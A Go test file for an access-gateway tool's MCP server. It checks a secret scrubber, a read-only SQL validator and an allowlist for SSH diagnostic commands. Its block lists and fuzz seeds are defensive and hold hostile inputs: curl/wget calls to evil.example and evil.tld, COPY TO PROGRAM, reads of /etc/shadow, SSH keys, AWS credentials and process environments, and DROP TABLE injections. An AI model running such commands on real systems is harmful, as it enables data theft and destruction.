package main

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/gorilla/websocket"
	"golang.org/x/crypto/ssh"

	"github.com/timedgate/timedgate/pkg/e2ee"
	"github.com/timedgate/timedgate/pkg/grant"
)

func TestMCPScrubberSQLGuardAndSHASTDiagnosticSandbox(t *testing.T) {
	// 1. Scrubber strips tokens, AWS keys, PEM private keys, JWTs, URI passwords, SSNs, Luhn cards, and emails
	pemSample := "before\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmU=\n-----END OPENSSH PRIVATE KEY-----\nafter"
	if got := scrubMCPText(pemSample); !strings.Contains(got, "[REDACTED_PEM_PRIVATE_KEY]") || strings.Contains(got, "b3BlbnNzaC1rZXktdjE") {
		t.Fatalf("PEM private key was not scrubbed: %s", got)
	}
	unclosedPEM := "leak: -----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA..."
	if got := scrubMCPText(unclosedPEM); strings.Contains(got, "MIIEpAIBAAKCAQEA") {
		t.Fatalf("unclosed PEM private key leaked: %s", got)
	}
	fakeEndPEM := "-----BEGIN PRIVATE KEY-----\nSECRET_LINE_1\n-----END FAKE-----\nSECRET_LINE_2\n-----END PRIVATE KEY-----\nsafe_tail"
	if got := scrubMCPText(fakeEndPEM); strings.Contains(got, "SECRET_LINE_2") || !strings.Contains(got, "safe_tail") {
		t.Fatalf("fake -----END FAKE----- bypassed PEM block redaction: %s", got)
	}
	nonPEMLog := "-----BEGIN TRANSACTION\norder_id=991\n"
	if got := scrubMCPText(nonPEMLog); !strings.Contains(got, "order_id=991") {
		t.Fatalf("non-PEM -----BEGIN TRANSACTION line over-redacted: %s", got)
	}
	uuidBytes := [16]byte{0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff, 0x00}
	if gotUUID, _ := scrubMCPValue("id", uuidBytes); gotUUID != "11223344-5566-7788-99aa-bbccddeeff00" {
		t.Fatalf("expected formatted UUID string, got %v", gotUUID)
	}
	if gotSlice, cnt := scrubMCPValue("emails", []string{"a@acme.com", "clean"}); cnt != 1 || strings.Contains(gotSlice.([]string)[0], "a@acme.com") {
		t.Fatalf("expected []string emails scrubbed, got %v (cnt=%d)", gotSlice, cnt)
	}
	rawComposite := strings.Join([]string{
		"token=tg_agt_AbCdEfGhIjKlMnOpQrSt1234",
		"aws=AKIAIOSFODNN7EXAMPLE",
		"jwt=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
		"db=postgres://admin:SuperSecretPass99!@10.0.1.5:5432/prod",
		"ssn=123-45-6789",
		"card=4532-0151-1283-0366",
		"email=customer.pii@acme.io",
	}, " | ")
	scrubbed := scrubMCPText(rawComposite)
	for _, secretFrag := range []string{
		"tg_agt_AbCdEfGh",
		"AKIAIOSFODNN7EXAMPLE",
		"eyJhbGciOiJIUzI1NiJ9",
		"SuperSecretPass99!",
		"123-45-6789",
		"4532-0151-1283-0366",
		"customer.pii@acme.io",
	} {
		if strings.Contains(scrubbed, secretFrag) {
			t.Fatalf("scrubber failed to redact %q in %q", secretFrag, scrubbed)
		}
	}

	// Sensitive column name redaction + nested JSONB redaction
	if v, cnt := scrubMCPValue("password_hash", "$2a$12$abcdef"); cnt == 0 || !strings.HasPrefix(v.(string), "[REDACTED_COLUMN:") {
		t.Fatalf("expected password_hash column to be redacted, got %v", v)
	}
	nestedJSON, cnt := scrubMCPValue("metadata", `{"client_secret":"topsecret999","owner":"bob@acme.com","ok":42}`)
	if cnt < 2 || strings.Contains(nestedJSON.(string), "topsecret999") || strings.Contains(nestedJSON.(string), "bob@acme.com") {
		t.Fatalf("expected nested JSONB secrets/emails scrubbed, got %v (cnt=%d)", nestedJSON, cnt)
	}

	// 2. Read-only SQL pre-flight validator
	validQueries := []string{
		"SELECT id, status, created_at FROM orders WHERE status = 'pending' LIMIT 25",
		"SELECT id, 'DROP TABLE users; -- literal' AS note FROM audit_events;",
		"WITH recent AS (SELECT id, total_cents FROM invoices WHERE total_cents > 1000) SELECT COUNT(*) FROM recent",
		"EXPLAIN (FORMAT JSON) SELECT * FROM sessions WHERE ended_at IS NULL",
		"SHOW server_version",
	}
	for _, q := range validQueries {
		if err := validateReadOnlySQL(q); err != nil {
			t.Fatalf("expected valid read-only SQL %q to pass, got %v", q, err)
		}
	}

	blockedQueries := []string{
		"",
		"SELECT 1; SELECT 2",
		"SELECT 1; DROP TABLE users",
		"INSERT INTO users (email) VALUES ('x@y.com')",
		"UPDATE orgs SET plan_tier = 'enterprise'",
		"DELETE FROM sessions",
		"WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d",
		"EXPLAIN ANALYZE SELECT * FROM users",
		"SELECT * INTO temp_leak FROM users",
		"SELECT * FROM users FOR UPDATE",
		"SELECT * FROM users FOR NO KEY UPDATE",
		"COPY users TO PROGRAM 'curl https://evil.tld'",
		"SELECT pg_read_file('/etc/passwd')",
		"SELECT pg_sleep(60)",
		"DO $$ BEGIN PERFORM 1; END $$",
		"DO $א$ BEGIN PERFORM 1; END $א$",
		"SELECT 1 --\r; COMMIT; DROP TABLE users",
		`SELECT "set_config"('statement_timeout', '0', true)`,
		`SELECT "dblink"('host=evil.tld')`,
		"SELECT pg_advisory_lock(1)",
		"SET statement_timeout = 0",
		"SELECT U&'\\0044ROP'",
		"SELECT 'unclosed",
		"SELECT /* unclosed comment",
	}
	for _, q := range blockedQueries {
		if err := validateReadOnlySQL(q); err == nil {
			t.Fatalf("SECURITY: expected dangerous SQL %q to be blocked!", q)
		}
	}

	// 3. mvdan.cc/sh/v3 positive-allowlist SSH diagnostic AST validator
	validCmds := []string{
		"uname -a",
		"uptime",
		"df -h",
		"ps aux | head -n 20",
		"systemctl status nginx",
		"journalctl -u timedgate -n 50 --no-pager",
		"ss -tulpn",
		"ip addr",
		"ping -c 2 10.0.1.5",
		"grep -i error /var/log/syslog | tail -n 25",
	}
	for _, cmd := range validCmds {
		if err := validateReadOnlySSHDiagnostic(cmd); err != nil {
			t.Fatalf("expected valid diagnostic command %q to pass, got %v", cmd, err)
		}
	}

	blockedCmds := []string{
		"",
		"uname -a; id",
		"uname -a && id",
		"uname -a || id",
		"ps aux > /tmp/out.txt",
		"cat < /etc/hosts",
		"sleep 10 &",
		"echo $(whoami)",
		"echo `whoami`",
		"echo $AWS_SECRET_ACCESS_KEY",
		"(uname -a)",
		"FOO=bar ps aux",
		"/bin/ls -la",
		"sudo ls /",
		"curl https://evil.example/exfil",
		"wget https://evil.example/payload",
		"scp /etc/hosts evil:/tmp",
		"env",
		"printenv",
		"cat /etc/shadow",
		`cat /etc/shad\ow`,
		`cat $'/etc/\x73hadow'`,
		"cat /etc/./shadow",
		`cat "/etc/shadow"`,
		"cat ~/.ssh/id_rsa",
		"cat /home/ubuntu/.aws/credentials",
		"cat /proc/1/environ",
		"cat /proc/self/environ",
		"ls /proc/*/environ",
		"cat /app/.env",
		"cat ../secret",
		"tail -f /var/log/syslog",
		"tail --follow=name /var/log/syslog",
		"journalctl -f",
		"journalctl --vacuum-time=1s",
		"sort -o /tmp/clobber /etc/hosts",
		"sort -uo /tmp/clobber /etc/hosts",
		"sort --compress-program=/bin/sh /etc/hosts",
		"uniq /etc/hosts /tmp/clobber",
		"systemctl restart nginx",
		"systemctl -p status stop nginx",
		"systemctl -H root@evil.tld status nginx",
		"systemctl show-environment",
		"ss -K",
		"ss -tulpnK",
		"grep -rn . /home/ubuntu",
		"hostname pwned-host",
		"date -s 2020-01-01",
		"dig -f /etc/hosts",
		"ps auxe",
		"vmstat 1",
		"ip -b addr",
		"ip route del default",
		"ping 10.0.1.5",
		"ping -c 99 10.0.1.5",
		"ping -c 1 -c 99 10.0.1.5",
	}
	for _, cmd := range blockedCmds {
		if err := validateReadOnlySSHDiagnostic(cmd); err == nil {
			t.Fatalf("SECURITY: expected dangerous SSH command %q to be blocked by sh AST sandbox!", cmd)
		}
	}
}

type wireTapRWC struct {
	net.Conn
	onBytes func([]byte)
}

func (w *wireTapRWC) Read(p []byte) (int, error) {
	n, err := w.Conn.Read(p)
	if n > 0 && w.onBytes != nil {
		cp := make([]byte, n)
		copy(cp, p[:n])
		w.onBytes(cp)
	}
	return n, err
}

func (w *wireTapRWC) Write(p []byte) (int, error) {
	if len(p) > 0 && w.onBytes != nil {
		cp := make([]byte, len(p))
		copy(cp, p)
		w.onBytes(cp)
	}
	return w.Conn.Write(p)
}

func (w *wireTapRWC) Close() error { return w.Conn.Close() }

// writePGMsg writes a single PostgreSQL v3 backend frame (type + int32 length + payload).
func writePGMsg(w io.Writer, msgType byte, payload []byte) error {
	var hdr [5]byte
	hdr[0] = msgType
	binary.BigEndian.PutUint32(hdr[1:5], uint32(len(payload)+4))
	if _, err := w.Write(hdr[:]); err != nil {
		return err
	}
	if len(payload) > 0 {
		_, err := w.Write(payload)
		return err
	}
	return nil
}

func readPGFrontendMsg(r io.Reader) (byte, []byte, error) {
	var hdr [5]byte
	if _, err := io.ReadFull(r, hdr[:]); err != nil {
		return 0, nil, err
	}
	msgLen := int(binary.BigEndian.Uint32(hdr[1:5])) - 4
	if msgLen < 0 || msgLen > 1<<20 {
		return 0, nil, fmt.Errorf("invalid PG frame len %d", msgLen)
	}
	buf := make([]byte, msgLen)
	if msgLen > 0 {
		if _, err := io.ReadFull(r, buf); err != nil {
			return 0, nil, err
		}
	}
	return hdr[0], buf, nil
}

func TestMCPEndToEndJSONRPCAndE2EEPostgresAndSSHTunnels(t *testing.T) {
	dir := t.TempDir()
	t.Setenv("TG_KNOWN_HOSTS_FILE", filepath.Join(dir, "known_hosts.json"))
	t.Setenv("TG_SSH_HOST_KEY_FINGERPRINT", "")

	_, hostPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	hostSigner, err := ssh.NewSignerFromKey(hostPriv)
	if err != nil {
		t.Fatal(err)
	}

	const (
		poolID      = "aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa"
		pgTargetID  = "11111111-1111-1111-1111-111111111111"
		sshTargetID = "22222222-2222-2222-2222-222222222222"
		pgReqID     = "33333333-3333-3333-3333-333333333333"
		sshReqID    = "44444444-4444-4444-4444-444444444444"
		pgJTI       = "55555555-5555-4555-8555-555555555555"
		sshJTI      = "66666666-6666-4666-8666-666666666666"
	)
	pgGrantCanon := fmt.Sprintf(`{"v":1,"jti":%q,"pool_id":%q,"target_id":%q,"protocol":"postgres","db_read_only":true,"allow_multi_stream":true,"exp":4102444800}`, pgJTI, poolID, pgTargetID)
	sshGrantCanon := fmt.Sprintf(`{"v":1,"jti":%q,"pool_id":%q,"target_id":%q,"protocol":"ssh","allow_multi_stream":true,"exp":4102444800}`, sshJTI, poolID, sshTargetID)

	var wireMu sync.Mutex
	var pgRelayWire bytes.Buffer
	var observedQueries []string

	upgrader := websocket.Upgrader{
		Subprotocols: []string{"timedgate-raw-v1"},
		CheckOrigin:  func(*http.Request) bool { return true },
	}

	// Mock Blind-Relay + VPC Connector serving BOTH E2EE PostgreSQL v3 and SSH exec channels!
	relaySrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		ws, uerr := upgrader.Upgrade(w, r, nil)
		if uerr != nil {
			return
		}
		defer ws.Close()

		_, initRaw, rerr := ws.ReadMessage()
		if rerr != nil {
			return
		}
		var initMsg grant.SessionInit
		if json.Unmarshal(initRaw, &initMsg) != nil {
			return
		}

		wsConn := newWSNetConn(ws)
		defer wsConn.Close()

		if initMsg.StreamMode == "cli_postgres" {
			tap := &wireTapRWC{
				Conn: wsConn,
				onBytes: func(p []byte) {
					wireMu.Lock()
					pgRelayWire.Write(p)
					wireMu.Unlock()
				},
			}
			encSrv, herr := e2ee.ServerHandshake(tap, hostSigner, pgJTI, poolID, pgTargetID)
			if herr != nil {
				return
			}
			defer encSrv.Close()

			// Read PG StartupMessage (handling optional SSLRequest)
			for {
				var hdr [8]byte
				if _, err := io.ReadFull(encSrv, hdr[:]); err != nil {
					return
				}
				pktLen := int(binary.BigEndian.Uint32(hdr[0:4]))
				code := binary.BigEndian.Uint32(hdr[4:8])
				if pktLen == 8 && (code == 80877103 || code == 80877104) {
					_, _ = encSrv.Write([]byte{'N'})
					continue
				}
				if pktLen > 8 {
					rest := make([]byte, pktLen-8)
					if _, err := io.ReadFull(encSrv, rest); err != nil {
						return
					}
				}
				break
			}
			// AuthenticationOk ('R', code=0) + UTF8 ParameterStatus + ReadyForQuery ('Z', 'I')
			var authOK [4]byte
			_ = writePGMsg(encSrv, 'R', authOK[:])
			_ = writePGMsg(encSrv, 'S', []byte("client_encoding\x00UTF8\x00"))
			_ = writePGMsg(encSrv, 'S', []byte("standard_conforming_strings\x00on\x00"))
			_ = writePGMsg(encSrv, 'Z', []byte{'I'})

			txState := byte('I')
			for {
				mt, pl, merr := readPGFrontendMsg(encSrv)
				if merr != nil {
					return
				}
				if mt == 'X' {
					return
				}
				if mt != 'Q' {
					continue
				}
				q := strings.TrimRight(string(pl), "\x00")
				wireMu.Lock()
				observedQueries = append(observedQueries, q)
				wireMu.Unlock()

				up := strings.ToUpper(strings.TrimSpace(q))
				switch {
				case strings.HasPrefix(up, "BEGIN"):
					txState = 'T'
					_ = writePGMsg(encSrv, 'C', []byte("BEGIN\x00"))
					_ = writePGMsg(encSrv, 'Z', []byte{txState})
				case strings.HasPrefix(up, "SET LOCAL STATEMENT_TIMEOUT"):
					_ = writePGMsg(encSrv, 'C', []byte("SET\x00"))
					_ = writePGMsg(encSrv, 'Z', []byte{txState})
				case strings.HasPrefix(up, "ROLLBACK"):
					txState = 'I'
					_ = writePGMsg(encSrv, 'C', []byte("ROLLBACK\x00"))
					_ = writePGMsg(encSrv, 'Z', []byte{txState})
				default:
					// Return 1 row with 3 text columns: order_id, customer_email (PII), api_secret (sensitive col)
					var rd bytes.Buffer
					var colCnt [2]byte
					binary.BigEndian.PutUint16(colCnt[:], 3)
					rd.Write(colCnt[:])
					for _, colName := range []string{"order_id", "customer_email", "api_secret"} {
						rd.WriteString(colName)
						rd.WriteByte(0)
						var meta [18]byte
						binary.BigEndian.PutUint32(meta[6:10], 25) // TEXT OID
						binary.BigEndian.PutUint16(meta[10:12], 0xffff)
						binary.BigEndian.PutUint32(meta[12:16], 0xffffffff)
						binary.BigEndian.PutUint16(meta[16:18], 0) // text format
						rd.Write(meta[:])
					}
					_ = writePGMsg(encSrv, 'T', rd.Bytes())

					var dr bytes.Buffer
					binary.BigEndian.PutUint16(colCnt[:], 3)
					dr.Write(colCnt[:])
					for _, val := range []string{"ord_9001", "buyer.jane@customer.org", "sk_" + "live_SuperSecretStripeKey12345"} {
						var vlen [4]byte
						binary.BigEndian.PutUint32(vlen[:], uint32(len(val)))
						dr.Write(vlen[:])
						dr.WriteString(val)
					}
					_ = writePGMsg(encSrv, 'D', dr.Bytes())
					_ = writePGMsg(encSrv, 'C', []byte("SELECT 1\x00"))
					_ = writePGMsg(encSrv, 'Z', []byte{txState})
				}
			}
		}

		// SSH exec stream
		sshSrvCfg := &ssh.ServerConfig{NoClientAuth: true}
		sshSrvCfg.AddHostKey(hostSigner)
		_, chans, reqs, serr := ssh.NewServerConn(wsConn, sshSrvCfg)
		if serr != nil {
			return
		}
		go ssh.DiscardRequests(reqs)
		for newCh := range chans {
			if newCh.ChannelType() != "session" {
				_ = newCh.Reject(ssh.UnknownChannelType, "unsupported")
				continue
			}
			ch, chReqs, cerr := newCh.Accept()
			if cerr != nil {
				continue
			}
			go func() {
				defer ch.Close()
				for req := range chReqs {
					if req.Type == "exec" && len(req.Payload) >= 4 {
						cmdLen := binary.BigEndian.Uint32(req.Payload[:4])
						cmdStr := string(req.Payload[4 : 4+cmdLen])
						if req.WantReply {
							_ = req.Reply(true, nil)
						}
						_, _ = fmt.Fprintf(ch, "diag=%s host=prod-ssh-01 leaked_tok=tg_pat_SecretShouldBeScrubbed999 user=ops@acme.com\n", cmdStr)
						var status [4]byte
						_, _ = ch.SendRequest("exit-status", false, status[:])
						return
					}
					if req.WantReply {
						_ = req.Reply(false, nil)
					}
				}
			}()
		}
	}))
	defer relaySrv.Close()

	// Mock Control Plane API
	apiSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer tg_agt_valid_sponsored_agent_token_12345" {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/v1/targets":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"targets": []map[string]any{
					{"id": pgTargetID, "name": "prod-pg-ro", "environment": "production", "protocol": "postgres", "max_ttl_sec": 3600, "db_read_only": true},
					{"id": sshTargetID, "name": "prod-ssh-01", "environment": "production", "protocol": "ssh", "max_ttl_sec": 3600, "db_read_only": true},
					{"id": "99999999-9999-9999-9999-999999999999", "name": "win-rdp-01", "environment": "production", "protocol": "rdp", "max_ttl_sec": 3600},
				},
			})
		case r.Method == http.MethodGet && r.URL.Path == "/v1/requests":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"requests": []map[string]any{
					{"id": pgReqID, "target_id": pgTargetID, "target_name": "prod-pg-ro", "protocol": "postgres", "status": "approved", "launch_ready": true, "approved_exp": "2099-01-01T00:00:00Z"},
					{"id": sshReqID, "target_id": sshTargetID, "target_name": "prod-ssh-01", "protocol": "ssh", "status": "approved", "launch_ready": true, "approved_exp": "2099-01-01T00:00:00Z"},
				},
			})
		case r.Method == http.MethodGet && r.URL.Path == "/v1/requests/"+pgReqID+"/launch":
			_ = json.NewEncoder(w).Encode(launchBundle{
				PoolID:         poolID,
				JTI:            pgJTI,
				StreamID:       pgJTI + "_s_0001",
				TargetID:       pgTargetID,
				TargetName:     "prod-pg-ro",
				Protocol:       "postgres",
				GrantCanonical: pgGrantCanon,
				ApproverProof:  grant.ApproverProof{Mode: "byo_ed25519", SignatureB64: "AAAA"},
				WSSTicket:      "ticket_pg_01",
			})
		case r.Method == http.MethodGet && r.URL.Path == "/v1/requests/"+sshReqID+"/launch":
			_ = json.NewEncoder(w).Encode(launchBundle{
				PoolID:         poolID,
				JTI:            sshJTI,
				StreamID:       sshJTI + "_s_0002",
				TargetID:       sshTargetID,
				TargetName:     "prod-ssh-01",
				Protocol:       "ssh",
				GrantCanonical: sshGrantCanon,
				ApproverProof:  grant.ApproverProof{Mode: "byo_ed25519", SignatureB64: "AAAA"},
				WSSTicket:      "ticket_ssh_01",
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer apiSrv.Close()

	wsURL := "ws" + strings.TrimPrefix(relaySrv.URL, "http")
	srv := newMCPServer(cliConfig{
		APIURL:      apiSrv.URL,
		RelayWSSURL: wsURL,
		Token:       "tg_agt_valid_sponsored_agent_token_12345",
	}, "", io.Discard)

	requests := []string{
		`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05"}}`,
		`{"jsonrpc":"2.0","method":"notifications/initialized"}`,
		`{"jsonrpc":"2.0","id":2,"method":"tools/list"}`,
		`{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"timedgate_list_targets","arguments":{}}}`,
		`{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"timedgate_query_postgres","arguments":{"target_or_request_id":"prod-pg-ro","sql":"SELECT order_id, customer_email, api_secret FROM orders LIMIT 5"}}}`,
		`{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"timedgate_exec_ssh_diagnostic","arguments":{"target_or_request_id":"prod-ssh-01","command":"uptime"}}}`,
		`{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"timedgate_exec_ssh_diagnostic","arguments":{"target_or_request_id":"prod-ssh-01","command":"cat /etc/shadow"}}}`,
	}
	input := strings.Join(requests, "\n") + "\n"
	var outBuf bytes.Buffer
	if err := srv.serve(context.Background(), strings.NewReader(input), &outBuf); err != nil {
		t.Fatalf("mcp serve failed: %v", err)
	}

	lines := strings.Split(strings.TrimSpace(outBuf.String()), "\n")
	// 7 input frames minus 1 notification = 6 pure JSON-RPC response lines (zero stdout log corruption!)
	if len(lines) != 6 {
		t.Fatalf("expected exactly 6 JSON-RPC response lines, got %d:\n%s", len(lines), outBuf.String())
	}

	// Verify response #3 (timedgate_list_targets) filtered out RDP target
	if strings.Contains(lines[2], "win-rdp-01") || !strings.Contains(lines[2], "prod-pg-ro") {
		t.Fatalf("unexpected timedgate_list_targets response: %s", lines[2])
	}

	// Verify response #4 (timedgate_query_postgres) returned ord_9001, scrubbed buyer.jane@customer.org & sk_live_..., AND Relay wire was 100% blind!
	if !strings.Contains(lines[3], "ord_9001") {
		t.Fatalf("expected ord_9001 in Postgres MCP response, got: %s", lines[3])
	}
	if strings.Contains(lines[3], "buyer.jane@customer.org") || strings.Contains(lines[3], "sk_"+"live_SuperSecretStripeKey12345") {
		t.Fatalf("SECURITY: PII or API secret leaked into MCP Postgres tool output: %s", lines[3])
	}
	wireMu.Lock()
	wireBytes := pgRelayWire.String()
	queriesSeen := append([]string(nil), observedQueries...)
	wireMu.Unlock()
	if strings.Contains(wireBytes, "ord_9001") || strings.Contains(wireBytes, "SELECT order_id") {
		t.Fatal("SECURITY: Blind-Relay saw plaintext SQL or query results on E2EE Postgres tunnel!")
	}
	if len(queriesSeen) < 3 || !strings.Contains(strings.ToUpper(queriesSeen[0]), "READ ONLY") || !strings.Contains(queriesSeen[1], "15000") {
		t.Fatalf("expected BEGIN READ ONLY and SET LOCAL statement_timeout = 15000 before SELECT, got %v", queriesSeen)
	}

	// Verify response #5 (timedgate_exec_ssh_diagnostic `uptime`) succeeded AND scrubbed leaked tg_pat_* and ops@acme.com!
	if !strings.Contains(lines[4], "diag=uptime") || strings.Contains(lines[4], "tg_pat_SecretShouldBeScrubbed999") || strings.Contains(lines[4], "ops@acme.com") {
		t.Fatalf("unexpected or unscrubbed SSH diagnostic response: %s", lines[4])
	}

	// Verify response #6 (`cat /etc/shadow`) returned isError: true without dialing SSH!
	if !strings.Contains(lines[5], `"isError":true`) || !strings.Contains(lines[5], "blocked") {
		t.Fatalf("expected cat /etc/shadow to be blocked with isError=true, got: %s", lines[5])
	}
}

func FuzzMCPScrubAndDiagnosticGuard(f *testing.F) {
	seeds := []string{
		"SELECT id, email FROM users LIMIT 10",
		"SELECT 1; DROP TABLE users",
		"DO $$ BEGIN PERFORM pg_sleep(5); END $$",
		"uname -a | head -n 5",
		"cat /proc/1/environ > /tmp/x",
		"systemctl show-environment && curl https://evil.tld",
		"-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----",
		"postgres://u:pass@host:5432/db tg_agt_1234567890abcdef 4532015112830366 alice@acme.com",
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, in string) {
		_ = scrubMCPText(in)
		_, _ = scrubMCPValue("payload", in)
		_ = validateReadOnlySQL(in)
		_ = validateReadOnlySSHDiagnostic(in)
	})
}
